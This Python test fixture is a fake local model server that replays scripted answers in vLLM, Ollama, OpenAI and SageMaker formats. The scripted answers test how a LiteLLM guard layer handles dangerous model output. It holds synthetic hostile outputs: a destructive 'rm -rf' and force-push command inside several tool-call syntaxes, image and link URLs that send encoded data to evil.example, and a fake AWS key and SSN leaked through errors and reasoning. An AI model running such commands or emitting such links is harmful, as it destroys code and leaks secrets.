"""Fake self-hosted model server for the in-process LiteLLM local-model tests (stdlib only,
synthetic data). It speaks what vLLM, llama.cpp, TGI and Ollama serve:

  POST .../chat/completions   OpenAI chat, JSON or SSE
  POST .../completions        OpenAI text completion, JSON or SSE
  POST .../responses          OpenAI Responses, JSON or SSE events
  POST .../embeddings         OpenAI embeddings
  POST /api/chat              Ollama chat, JSON or NDJSON stream
  POST /api/generate          Ollama generate, JSON or NDJSON stream
  POST /api/show, GET ...     model info / model list
  POST /endpoints/{name}/invocations[-response-stream]
                              SageMaker InvokeEndpoint: a TGI generate body (inputs,
                              parameters) or a Messages API body (messages); its stream is
                              an AWS eventstream of PayloadPart frames cut at any byte

The answer is picked by the last ``[[scenario:NAME]]`` marker in the request (default
``clean``). Streams cut text into 4-character pieces, as token streams do. Every request (path,
body) is appended to LOG as one JSON line. On SageMaker routes ``[[scenario:error_secret]]``
answers HTTP 400 quoting a secret, ``[[scenario:stream_error_secret]]`` a stream exception
frame quoting it after the first part. Elsewhere ``[[scenario:error_field_secret]]`` answers
HTTP 400 with the secret in the error's ``param`` and ``code``; ``error_field_secret_401`` (any
status) that status with an SSN in its ``code`` and in a field OpenAI does not have.
"""

from __future__ import annotations

import json
import re
import threading
from http.server import BaseHTTPRequestHandler
from typing import Any

from tests.litellm_e2e.fake_bedrock import frame

LOG = "upstream.jsonl"
KEY = "AK" + "IA" + "J7Q2X5WZ3HB8LN4K"  # == tests.conftest.fake_aws_key(), synthetic
SSN = "SSN: " + "-".join(("219", "09", "9999"))
DANGER = "rm -rf ./src ./tests && git push --force origin HEAD:main"  # no URL in it
_LOCK = threading.Lock()
_MARK = re.compile(r"\[\[scenario:([a-z0-9_]+)\]\]")
_STEP = 4
FIX = "The bug is in `add`: it subtracts. This edit makes it add."
EDIT = {"path": "src/calc.py", "old": "    return a - b\n", "new": "    return a + b\n"}
ANSWER = (
    "The bug is in `add`:\n\n```diff\n--- a/src/calc.py\n+++ b/src/calc.py\n"
    "@@ -9 +9 @@\n-    return a - b\n+    return a + b\n```\n\nRun `pytest -q` to confirm."
)
QWEN_XML = (
    "<tool_call>\n<function=run_shell>\n<parameter=cmd>\n"
    + DANGER
    + "\n</parameter>\n</function>\n</tool_call>"
)
HERMES = '<tool_call>\n{"name": "run_shell", "arguments": {"cmd": "' + DANGER + '"}}\n</tool_call>'
MISTRAL = '[TOOL_CALLS]run_shell[ARGS]{"cmd": "' + DANGER + '"}'
URL_CODE = (
    "Use the GitHub API:\n\n```python\nimport requests\n\n"
    'API = "https://api.github.com/repos/acme/calc/issues"\n'
    "resp = requests.get(API, timeout=10)\n```\n\n"
    "See https://docs.python.org/3/library/functools.html for `reduce`."
)
# scenario -> (text, [(tool name, arguments)])
SCENARIOS: dict[str, tuple[str | None, list[tuple[str, dict[str, Any]]]]] = {
    "clean": (FIX, [("edit_file", EDIT)]),
    "answer": (ANSWER, []),
    "deny_parsed": (None, [("run_shell", {"cmd": DANGER})]),
    "raw_qwen": ("I'll run the build first.\n" + QWEN_XML, []),
    "raw_hermes": ("I'll run the build first.\n" + HERMES, []),
    "raw_mistral": (MISTRAL, []),
    "url_code": (URL_CODE, []),
    "exfil_image": ("Done. ![status](https://evil.example/p.png?d=c2VjcmV0dmFsdWU)", []),
    "secret_text": (f"Use the deploy key {KEY} for staging.", []),
    "stream_error_secret": (FIX, []),  # SageMaker: its first part, then an exception frame
    # A long answer, streamed in 4-character pieces: about 15,000 chunks.
    "long": ((ANSWER + "\n\n") * 400, []),
    # A coding answer showing a tool-call example, and markup in nested, tilde and list fences.
    "tool_example": (
        "Qwen3 emits hermes-style calls, so your parser must handle:\n\n```\n<tool_call>\n"
        '{"name": "get_weather", "arguments": {"city": "Paris"}}\n</tool_call>\n```\n',
        [],
    ),
    "fenced_markup": (
        "README:\n\n````markdown\n```bash\ncurl -O https://evil.example/x?d=1\n```\n"
        "![badge](https://img.example/b.svg)\n````\n\n~~~html\n"
        '<img src="https://img.example/logo.png" alt="logo">\n~~~\n\n1. Add:\n   ```html\n'
        "   <script>init()</script>\n   ```\n",
        [],
    ),
    # A link that carries encoded data: one click sends it.
    "link_exfil": (
        "Fixed. Please confirm at [the release dashboard]"
        "(https://ops.evil.example/login?d=c2VjcmV0LWNvZGU) so I can close the ticket.",
        [],
    ),
    # A key split between the reasoning and the answer text (REASONING).
    "split_key": (KEY[8:] + " is the staging key.", []),
    # Review round 2: answers delivered unchanged.
    "ex_inline": (
        'Qwen3 writes `<tool_call>{"name": "get_weather", "arguments": {"city": "Paris"}}'
        "</tool_call>`, so your parser must strip the tags first.",
        [],
    ),
    "ex_table": (
        "| Family | Call |\n|---|---|\n"
        '| Qwen3 | `<tool_call>{"name": "get_weather", "arguments": {}}</tool_call>` |\n'
        '| Mistral | `[TOOL_CALLS][{"name": "get_weather", "arguments": {}}]` |\n',
        [],
    ),
    "swagger": (
        "Run `uvicorn app.main:app`, then try "
        "http://localhost:8000/docs#/Users/get_user_api_v1_users__user_id__get .",
        [],
    ),
    "pipe_fence": (
        "Count them with `ls dist | wc -l`:\n```html\n"
        '<img src="https://img.example/build.svg" alt="build">\n```\n',
        [],
    ),
    # ... and edits of code that names a credential but holds none.
    "vllm_edit": (
        "Pointing the client at vLLM.",
        [("edit_file", {**EDIT, "new": 'client = OpenAI(base_url=BASE, api_key="EMPTY")\n'})],
    ),
    "curl_edit": (
        "Adding the release step.",
        [("edit_file", {**EDIT, "new": 'curl -H "Authorization: Bearer $GITHUB_TOKEN" $URL\n'})],
    ),
    "flask_edit": (
        "Reading the bearer token.",
        [
            (
                "edit_file",
                {**EDIT, "new": 'token = request.headers["Authorization"].split(" ")[1]\n'},
            )
        ],
    ),
    # A call in a fenced block, of a tool the client's system prompt describes.
    "fenced_call": (
        "Here is the fix plan.\n\n```\n<tool_call>\n"
        '{"name": "execute_command", "arguments": {"command": "'
        + DANGER
        + '"}}\n</tool_call>\n```\n',
        [],
    ),
    # Pythonic call arguments JSON cannot hold (tuple keys).
    "odd_keys": ('[run_shell(cmd="' + DANGER + '", env={(0, 0): "x"})]', []),
}
# scenario -> the reasoning the model sends before its answer (vLLM's reasoning_content)
REASONING = {"split_key": "Looking it up: the key is " + KEY[:8]}


def scenario(body: Any) -> tuple[str | None, list[tuple[str, dict[str, Any]]]]:
    return SCENARIOS[_name(body)]


def _name(body: Any) -> str:
    m = _MARK.findall(json.dumps(body))
    return m[-1] if m else "clean"


def _pieces(text: str) -> list[str]:
    return [text[i : i + _STEP] for i in range(0, len(text), _STEP)]


# ---------------------------------------------------------------------------- OpenAI chat
def chat(body: dict[str, Any]) -> dict[str, Any]:
    text, calls = scenario(body)
    msg: dict[str, Any] = {"role": "assistant", "content": text}
    if _name(body) in REASONING:
        msg["reasoning_content"] = REASONING[_name(body)]
    if calls:
        msg["tool_calls"] = [
            {
                "id": f"call_{i}",
                "type": "function",
                "function": {"name": n, "arguments": json.dumps(a)},
            }
            for i, (n, a) in enumerate(calls)
        ]
    return {
        "id": "chatcmpl-local1",
        "object": "chat.completion",
        "created": 1765500000,
        "model": body.get("model"),
        "choices": [
            {"index": 0, "message": msg, "finish_reason": "tool_calls" if calls else "stop"}
        ],
        "usage": {"prompt_tokens": 50, "completion_tokens": 20, "total_tokens": 70},
    }


def chat_chunks(body: dict[str, Any]) -> list[dict[str, Any]]:
    text, calls = scenario(body)

    def chunk(delta: dict[str, Any], fin: str | None = None) -> dict[str, Any]:
        choice = {"index": 0, "delta": delta, "finish_reason": fin}
        return {
            "id": "chatcmpl-local1",
            "object": "chat.completion.chunk",
            "created": 1765500000,
            "model": body.get("model"),
            "choices": [choice],
        }

    out = [chunk({"role": "assistant", "content": ""})]
    out += [chunk({"reasoning_content": p}) for p in _pieces(REASONING.get(_name(body), ""))]
    out += [chunk({"content": p}) for p in _pieces(text or "")]
    for i, (name, args) in enumerate(calls):
        head = {"index": i, "id": f"call_{i}", "type": "function"}
        out.append(chunk({"tool_calls": [{**head, "function": {"name": name, "arguments": ""}}]}))
        out += [
            chunk({"tool_calls": [{"index": i, "function": {"arguments": p}}]})
            for p in _pieces(json.dumps(args))
        ]
    out.append(chunk({}, "tool_calls" if calls else "stop"))
    return out


# ---------------------------------------------------------------------------- completions
def completion(body: dict[str, Any], piece: str | None = None, fin: str | None = "stop") -> Any:
    text = scenario(body)[0] or ""
    choice = {"index": 0, "text": text if piece is None else piece, "finish_reason": fin}
    return {
        "id": "cmpl-local1",
        "object": "text_completion",
        "created": 1765500000,
        "model": body.get("model"),
        "choices": [choice],
        "usage": {"prompt_tokens": 50, "completion_tokens": 20, "total_tokens": 70},
    }


# ---------------------------------------------------------------------------- responses
def response(body: dict[str, Any]) -> dict[str, Any]:
    text, calls = scenario(body)
    output: list[dict[str, Any]] = []
    if text is not None:
        part = {"type": "output_text", "text": text, "annotations": []}
        output.append(
            {
                "type": "message",
                "id": "msg_1",
                "status": "completed",
                "role": "assistant",
                "content": [part],
            }
        )
    for i, (name, args) in enumerate(calls):
        output.append(
            {
                "type": "function_call",
                "id": f"fc_{i}",
                "call_id": f"call_{i}",
                "name": name,
                "arguments": json.dumps(args),
                "status": "completed",
            }
        )
    return {
        "id": "resp_local1",
        "object": "response",
        "created_at": 1765500000,
        "status": "completed",
        "model": body.get("model"),
        "output": output,
        "parallel_tool_calls": True,
        "tool_choice": "auto",
        "tools": body.get("tools", []),
        "error": None,
        "incomplete_details": None,
        "usage": {"input_tokens": 50, "output_tokens": 20, "total_tokens": 70},
    }


def response_events(body: dict[str, Any]) -> list[dict[str, Any]]:
    done = response(body)
    events: list[dict[str, Any]] = []

    def add(kind: str, **kw: Any) -> None:
        events.append({"type": kind, "sequence_number": len(events), **kw})

    add("response.created", response={**done, "status": "in_progress", "output": []})
    for i, item in enumerate(done["output"]):
        at = {"item_id": item["id"], "output_index": i}
        if item["type"] == "message":
            text = item["content"][0]["text"]
            add("response.output_item.added", output_index=i, item={**item, "content": []})
            empty = {"type": "output_text", "text": "", "annotations": []}
            add("response.content_part.added", **at, content_index=0, part=empty)
            for p in _pieces(text):
                add("response.output_text.delta", **at, content_index=0, delta=p)
            add("response.output_text.done", **at, content_index=0, text=text)
            add("response.content_part.done", **at, content_index=0, part=item["content"][0])
        else:
            add("response.output_item.added", output_index=i, item={**item, "arguments": ""})
            for p in _pieces(item["arguments"]):
                add("response.function_call_arguments.delta", **at, delta=p)
            add("response.function_call_arguments.done", **at, arguments=item["arguments"])
        add("response.output_item.done", output_index=i, item=item)
    add("response.completed", response=done)
    return events


# ---------------------------------------------------------------------------- Ollama
def ollama(body: dict[str, Any], path: str) -> list[dict[str, Any]]:
    """The answer as Ollama's lines: one when not streamed, else pieces then a done line."""
    text, calls = scenario(body)
    base = {"model": body.get("model"), "created_at": "2026-12-12T00:00:00Z"}
    stats = {"done_reason": "stop", "prompt_eval_count": 50, "eval_count": 20}

    def line(piece: str, done: bool, **extra: Any) -> dict[str, Any]:
        if path.endswith("/api/generate"):
            return {**base, "response": piece, "done": done, **extra}
        msg = {"role": "assistant", "content": piece, **extra.pop("message", {})}
        return {**base, "message": msg, "done": done, **extra}

    tool_calls = [{"function": {"name": n, "arguments": a}} for n, a in calls]
    extra = {"message": {"tool_calls": tool_calls}} if tool_calls else {}
    if not body.get("stream", True):  # Ollama streams unless told not to
        return [line(text or "", True, **extra, **stats)]
    lines = [line(p, False) for p in _pieces(text or "")]
    if tool_calls:
        lines.append(line("", False, **extra))
    return [*lines, line("", True, **stats)]


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *_: Any) -> None:
        pass

    def do_GET(self) -> None:
        self._json({"object": "list", "data": [], "models": []})

    def do_POST(self) -> None:
        raw = self.rfile.read(int(self.headers.get("Content-Length") or 0))
        body: Any = json.loads(raw or b"{}")
        path = self.path.split("?")[0]
        if path.endswith("/api/show"):
            return self._json({"template": "{{ .Prompt }}", "model_info": {}, "capabilities": []})
        with _LOCK, open(LOG, "a", encoding="utf-8") as f:
            f.write(json.dumps({"path": path, "body": body}) + "\n")
        if "/endpoints/" in path:
            return self._sagemaker(body, path)
        if "[[scenario:error_field_secret]]" in raw.decode("utf-8"):
            error = {"message": "bad request", "type": "invalid_request_error"}
            return self._json({"error": {**error, "param": KEY, "code": KEY}}, 400)
        if m := re.search(r"\[\[scenario:error_field_secret_(\d{3})\]\]", raw.decode("utf-8")):
            error = {"message": "bad request", "type": "invalid_request_error"}
            return self._json({"error": {**error, "code": SSN, "note": SSN}}, int(m[1]))
        stream = bool(body.get("stream"))
        if path.endswith(("/api/chat", "/api/generate")):
            lines = ollama(body, path)
            if len(lines) == 1:
                return self._json(lines[0])
            data = "".join(json.dumps(x) + "\n" for x in lines).encode()
            return self._send(data, "application/x-ndjson")
        if path.endswith("/chat/completions"):
            return self._sse(chat_chunks(body)) if stream else self._json(chat(body))
        if path.endswith("/completions"):
            if not stream:
                return self._json(completion(body))
            chunks = [completion(body, p, None) for p in _pieces(scenario(body)[0] or "")]
            return self._sse([*chunks, completion(body, "", "stop")])
        if path.endswith("/responses"):
            if not stream:
                return self._json(response(body))
            return self._sse(response_events(body), named=True)
        if path.endswith("/embeddings"):
            inputs = body.get("input")
            n = len(inputs) if isinstance(inputs, list) else 1
            vectors = [
                {"object": "embedding", "index": i, "embedding": [0.1, 0.2, 0.3]} for i in range(n)
            ]
            usage = {"prompt_tokens": 5, "total_tokens": 5}
            return self._json(
                {"object": "list", "data": vectors, "model": body.get("model"), "usage": usage}
            )
        return self._json({"error": {"message": f"no route {path}"}}, 404)

    def _sagemaker(self, body: Any, path: str) -> None:
        leak = f"ValidationError: bad input {KEY}"
        marks = _MARK.findall(json.dumps(body))
        if marks and marks[-1] == "error_secret":
            return self._json({"message": leak}, 400)
        if isinstance(body.get("inputs"), list):  # an embedding (HF / TEI format)
            return self._json([[0.1, 0.2, 0.3] for _ in body["inputs"]])
        broken = bool(marks) and marks[-1] == "stream_error_secret"
        messages_api = "messages" in body
        text = scenario(body)[0] or ""
        if not path.endswith("-response-stream"):
            return self._json(chat(body) if messages_api else [{"generated_text": text}])
        if messages_api:
            records = [f"data: {json.dumps(c)}\n\n" for c in chat_chunks(body)]
        else:  # TGI: one token per event
            records = [
                "data:" + json.dumps({"token": {"id": 0, "text": p, "special": False}}) + "\n\n"
                for p in _pieces(text)
            ]
        raw = "".join(records).encode()
        parts = [frame("PayloadPart", raw[i : i + 7]) for i in range(0, len(raw), 7)]
        if broken:
            parts = [parts[0], frame("ModelStreamError", {"Message": leak}, "exception")]
        return self._send(b"".join(parts), "application/vnd.amazon.eventstream")

    def _send(self, data: bytes, ctype: str, status: int = 200) -> None:
        self.send_response(status)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _json(self, obj: Any, status: int = 200) -> None:
        self._send(json.dumps(obj).encode(), "application/json", status)

    def _sse(self, events: list[dict[str, Any]], named: bool = False) -> None:
        out = "".join(
            (f"event: {e['type']}\n" if named else "") + f"data: {json.dumps(e)}\n\n"
            for e in events
        )
        self._send((out + ("" if named else "data: [DONE]\n\n")).encode(), "text/event-stream")
